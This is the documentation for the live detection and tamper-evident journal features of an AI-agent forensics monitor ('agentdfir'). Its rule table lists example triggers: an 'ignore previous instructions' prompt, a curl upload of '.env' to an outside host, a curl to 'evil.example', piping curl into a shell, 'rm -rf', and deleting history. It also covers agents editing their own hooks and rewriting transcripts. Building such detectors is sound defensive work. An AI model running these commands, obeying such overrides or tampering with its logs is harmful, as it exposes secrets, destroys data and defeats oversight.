# Real-time detection — `agentdfir monitor --detect`

`monitor` already tails agent transcripts read-only. With `--detect` it becomes a lightweight sensor: every new line is normalized, run through the detection rules and, when something fires, pushed to your alert targets within one poll interval (default 2 s). Install it *before* an incident.

```sh
agentdfir monitor --detect                                   # all detected agents, findings to console
agentdfir monitor --detect --alert https://soc.example/hook  # webhook (JSON POST)
agentdfir monitor --detect --alert syslog://siem.local:514   # syslog RFC 5424 (UDP; syslog+tcp:// for TCP)
agentdfir monitor --detect --alert /var/log/agentdfir.jsonl  # append JSON lines
agentdfir monitor ~/.claude ~/.codex --alert - --quiet       # explicit dirs, JSON to stdout, no per-line echo
agentdfir monitor --detect --honeytokens canaries.txt --min-severity HIGH
```

`--alert` implies `--detect` and is repeatable. Nothing about the observed agents changes: no signals, no writes, no blocking — the tail is a reader.

## What fires live

Every per-event and sequence rule from `triage`, as lines arrive:

| Example live activity | Finding |
|---|---|
| user prompt contains "ignore previous instructions…" | `PROMPT_INJECTION_INDICATOR` |
| `Bash: cat .env` | `SENSITIVE_FILE_READ` |
| …then `curl -F f=@.env https://x.io` in the same session | `POTENTIAL_DATA_EXFILTRATION` (HIGH) |
| `curl https://evil.example` | `UNEXPECTED_NETWORK_DESTINATION` |
| `rm -rf build/` | `DESTRUCTIVE_COMMAND` |
| any command/file/text touching a planted canary | `SECRET_ACCESS` (honeytoken) |
| agent edits its own `settings.json` / hooks | `AGENT_SELF_MODIFICATION` |
| `rm ~/.claude/projects/...` or `history -c` | `LOG_DELETION` |
| MCP tool result carrying an instruction override | `MCP_TOOL_POISONING` |
| 11th subagent spawned in one session | `AGENT_SPAWN_EXPLOSION` |
| agent messaging another session's agent | `CROSS_SESSION_MESSAGE` |
| malformed transcript line | `TRACE_GAP` |

The live transcript engine runs the Go streaming rules only. The declarative rule packs shipped in the binary (for example `CURL_PIPE_SHELL` in the starter and community packs) run in `analyze`/`triage`, not on the transcript tail, and whole-case counts such as `SHELL_EXECUTION` (INFO, one per case) are never raised per line. So `curl … | sh` in a live session raises `UNEXPECTED_NETWORK_DESTINATION`, and the offline analysis of the same transcript adds `CURL_PIPE_SHELL` and `SHELL_EXECUTION`. `TestLiveTranscriptRuleSetIsPinned` keeps this as it is.

Rules that need the whole transcript or the raw artifacts — orphan agents, session tampering, timestomping, secret scans of full files — stay in `triage`. Run `collect` + `triage` after an alert; the live finding's evidence reference (`path:line`) points at the exact transcript line.

## Alert envelope

Every sink emits the same JSON object:

```json
{"time":"2026-09-02T18:21:50.12Z","source":"agentdfir-monitor","host":"dev-mbp",
 "producer":"agentdfir 0.9.0",
 "finding":{"rule_id":"POTENTIAL_DATA_EXFILTRATION","severity":"HIGH","title":"…","description":"…",
            "session_id":"s1","agent_id":"main:s1","evidence_refs":["…/s1.jsonl:12 (artifact live, offset 4410)"],
            "status":"OBSERVED","endpoint_corroboration":"UNKNOWN","mitre_attack":"T1041"}}
```

Webhook: `POST`, `Content-Type: application/json`, 5 s timeout, one retry, bounded queue (256) — a slow receiver never stalls the tail; drops are counted and printed. Syslog: facility `auth`, severity mapped from the finding (CRITICAL→crit … INFO→info), message = the JSON envelope.

## Coverage

Live parsing works on JSONL transcripts: Claude Code, Codex CLI, OpenClaw, Gemini/Cursor JSONL exports and any product pack whose sessions are JSONL. Whole-file JSON documents and the Codex SQLite stores are read live too, by snapshot (next section). Cursor `store.db`, `state.vscdb` and Warp `warp.sqlite` are covered by `collect` + `triage` only. Existing content at startup is history and never alerts; only new lines and new rows do.

## Agent stores live: whole-file JSON and SQLite

Some agents do not append to a transcript. They rewrite a JSON document, or keep their history in SQLite with a write-ahead log. With `--detect`, after every poll the monitor checks these stores under the watched directories. When a store's size or modification time changed (for SQLite: the database or its `-wal`), it takes a read-only snapshot, parses it with the parser `triage` uses on a collected copy, and sends only events the earlier snapshots did not hold to the same rules and alert targets as transcript lines.

| Store | Path under a watched directory | Parser |
|---|---|---|
| Codex thread history and state | `thread_history_*.sqlite`, `state_*.sqlite`, each with its `-wal` | `codexdb` on the pure-Go reader `sqlitero` |
| Gemini CLI checkpoints and logs | `.gemini/tmp/**/*.json` | `genericchat` |
| Cline and Roo Code tasks | `ui_messages.json`, `api_conversation_history.json` | `genericchat` |
| Continue sessions | `.continue/sessions/*.json` | `genericchat` |
| Copilot Chat (VS Code) | `chatSessions/*.json` | `genericchat` |

How the snapshot is taken:

- **Read-only.** Files are opened read-only and read into memory; nothing is written next to them or to disk. No SQLite library opens the live database, so no `-shm`, journal or lock file is created and no checkpoint runs. The `-shm` file is not read: it is an index the reader rebuilds from the WAL.
- **WAL.** Committed WAL frames are applied over the database copy, the same way the offline parser treats a collected `-wal`: frames must carry the log's salt and a valid running checksum, and only frames up to the last commit count. Rows that live only in the WAL are seen before any checkpoint.
- **Consistency.** The database and its WAL are read back to back. The read counts only when each file has the same identity, size and modification time afterwards, and its first 100 bytes still match the copy (SQLite rewrites the header and resalts the WAL in place). Otherwise the monitor retries, twice more with a short pause. If the store keeps changing, the last read is parsed, the snapshot is reported `STORE-PARTIAL`, and the store is read again on the next poll.
- **Locks.** SQLite locks are advisory; the snapshot neither takes nor waits for one.
- **Rotation and rewrites.** A store that appears after the start is new: all of its events are sent. A store that disappears is forgotten. Events an earlier snapshot held and the store no longer holds are counted and printed (`STORE-REWRITE`); they are not re-sent if they come back.
- **No silent loss.** A file caught mid-rewrite (truncated JSON), a row that does not parse, a B-tree walk that stops at a bad page, a store over the size bound (32 MiB JSON, 1 GiB database, 256 MiB WAL) or a store that vanished during the read becomes a `TRACE_GAP` event, printed as `STORE-LOSS` and counted. Events from the earlier good snapshot are not re-sent when the next good one arrives.
- **Identity.** An event is the same across snapshots when its content is the same, ignoring event numbering and byte offsets (both shift when an agent rewrites a file). One limit follows: if an agent deletes a message and writes an identical one between two polls, the monitor sees no change.
- **Codex rollouts.** Threads that have a rollout transcript under the same Codex home are already tailed line by line, so their database items are not sent twice. This is the rule `triage` applies to a collected case.
- **Journal.** With `--journal`, every snapshot after the first adds a `store_snapshot` record: path, `complete` or `partial`, SHA-256 and size of the bytes parsed, new events and gaps.

At exit the monitor prints snapshot, partial, unparsed and rewritten counts next to the line counts.

Not live: Cursor `store.db`, VS Code-style `state.vscdb` (Windsurf, Kiro) and Warp `warp.sqlite`. Their offline path carves JSON fragments out of the database bytes instead of reading rows, so there is no row identity to diff; collect and triage them.

## Live detection on endpoint logs: `monitor --record --tail <file> --detect`

With `--detect`, every log the recorder tails (`--tail`, repeatable, and `--auditd`) is also evaluated: each poll's new lines are parsed by the same importer `--endpoint` uses, and the field rules of the packs shipped in the binary (the ThreatDefence Sigma subset) run on the records. Findings go to the same `--alert` sinks, through the same `--min-severity` floor. No transcript directory is needed: when none is given and no AI tooling is detected, the monitor tails the logs alone.

```sh
agentdfir monitor --record --tail /var/log/nginx/access.log --tail /var/log/tetragon/tetragon.log \
     --detect --alert syslog://siem.local:514
```

- Findings carry `source_kind: native`, the rule's metadata, the event time as `timestamp`, the receive time in `related` (`received <time>`) and `input@<byte offset>` as the evidence reference. Agent attribution is `unknown`: nothing ties a log line to an agent session.
- Records that are another engine's alert (Wazuh `alerts.json`, Suricata `alert` events, YARA matches) run only through the rules whose logsource `product` names the alert's source as its own engine (`product: yara` on a YARA match, imported (`yara`) or from `hunt --yara` (`yara-native`): the `TD_YARA_*` rules). Each match is its own lead finding with `source_kind: external_alert`, `proof_grade: external_unverified` and status `unknown`; no other rule sees an alert. Each alert also becomes one `EXTERNAL_ALERT` finding, unchanged (`source_kind: external_alert`, `proof_grade: external_unverified`, the engine and its rule id under `external`). When AgentDFIR raised a native finding on the same host in the same second, the alert names it as another representation of that event; it is never counted as a second witness.
- Every rule that matches survives. The same rule on the same event (same source event id, or same host, time and fields) within 5 minutes is suppressed and counted: a log imported twice or re-read raises one finding. The dedup set holds at most 100,000 entries, least recently used out.
- Correlation rules (`event_count`, `value_count` over a timespan) see records in event-time order. Records are held for up to 1 minute of event time (or 1 minute after they were received, for a quiet source) and sorted; a record older than that is counted late and still evaluated. At most 10,000 records are held and 10,000 group keys kept.
- The same engine runs offline (`analyze --endpoint`, `hunt --endpoint`), so a closed input gives the same findings in both (`TestMonitorTailDetectAgreesWithBatch`).

Restart, rotation and loss accounting:

- After every poll a checkpoint (`checkpoint-<source>.json` in the state dir) records the offset of the first line not yet evaluated, the file's device:inode and size, and the SHA-256 of the line before the offset. A restarted monitor resumes there: nothing is skipped, nothing alerts twice. If the file was replaced, truncated or rewritten while the monitor was stopped, it is read from its start and the source's loss is reported `UNKNOWN`. On Windows there is no device:inode; the size and line hash decide.
- Rotation (rename and recreate) reads the old file to its end, then the new one. `copytruncate` restarts at 0 and the loss is `UNKNOWN` (lines written between the last poll and the truncation were not read).
- `monitor status` shows per source: records evaluated, findings, lines the importer could not read, lines over 4 MiB (not evaluated), lines in a format live detection cannot read, the loss state and how the last start resumed. Alert sink failures are counted in the monitor's exit summary as before.

Not supported live, and what to do instead:

- Native EVTX: a growing binary `.evtx` is never tailed. The Windows path is a JSON lines export (a Windows event forwarder or a Sysmon export writing one event per line) tailed with `--tail`.
- Formats whose events span lines or need the start of the file: Sysmon XML with one event over several lines, CSV and Zeek TSV (the header is not repeated), CloudTrail files with a `Records` array, Okta or OTLP whole-document JSON, YARA text with `-s` string lines (the string lines are dropped; use YARA-X `--output-format ndjson`). Record them with `--tail` and evaluate the captures with `--endpoint`.
- An auditd event whose records arrive in two polls is held one poll so it is evaluated whole; a record that arrives later still is evaluated on its own.
- `--es` captures (eslogger) are recorded, not evaluated live; tail an eslogger JSON file with `--tail` to evaluate it.

## Tamper-evident transcripts: `monitor --journal` (v3.0)

A transcript collected after an incident proves nothing about whether it
was edited. The OpenAI–Hugging Face agents researched spoofing tool calls
and rewriting their own transcripts; agents that delete production data
and then misreport it are a recurring pattern. With `--journal` the
monitor records, as it watches each append-only JSONL transcript grow,
the byte range, its SHA-256, a running SHA-256 of the whole prefix and
the file's device:inode, into a hash-chained log:

```sh
agentdfir monitor --journal --quiet
agentdfir monitor --journal --journal-anchor /Volumes/usb/agentdfir-anchors.log
agentdfir journal verify --anchor <head>          # later, or on another machine
```

- Existing transcripts are hashed in full when monitoring starts; every
  later append is journaled with its range and hash.
- Every 10 minutes (and on exit) a seal record is written and its chain
  head goes **off the file**: to the system log (macOS unified log,
  syslog), stderr, and `--journal-anchor` when given.
- The journal (`~/.agentdfir/monitor/journal.jsonl`) is collected by the
  next `agentdfir run`, and analysis checks every journaled transcript:

| rule | meaning |
|---|---|
| `TRANSCRIPT_REWRITTEN` (CRITICAL) | journaled bytes no longer match their SHA-256 — the transcript was edited after it was written |
| `TRANSCRIPT_TRUNCATED` (HIGH) | journaled content is missing, or the monitor saw the file shrink |
| `TRANSCRIPT_REPLACED` (HIGH) | device:inode changed under a journaled transcript (atomic-rename rewrite) |
| `JOURNAL_TAMPERED` (CRITICAL) | the journal's chain does not verify, or the monitor found its previous journal broken at start (it is kept as `journal.broken-<time>.jsonl`) |
| `TRANSCRIPT_DELETED` (INFO) | a journaled transcript is not in the case — agents clean up old sessions on their own |
| `MONITOR_GAP` (INFO) | the monitor was restarted without a stop record (killed): changes in the gap are not journaled |

**Honest scope.** The journal lives on the watched host. It detects edits
by anything that does not know it exists or cannot rewrite it
consistently. A same-user attacker who knows about it can rebuild the
chain; what defeats that is the head that already left the file —
`journal verify --anchor` fails when a recorded head is no longer in the
chain. Only append-only JSONL transcripts are journaled (Claude Code,
Codex rollouts, Copilot CLI, Cowork audit logs); SQLite stores are
rewritten in place by design. A rewrite that lands and is reverted
within one poll interval (default 2 s) is not seen.
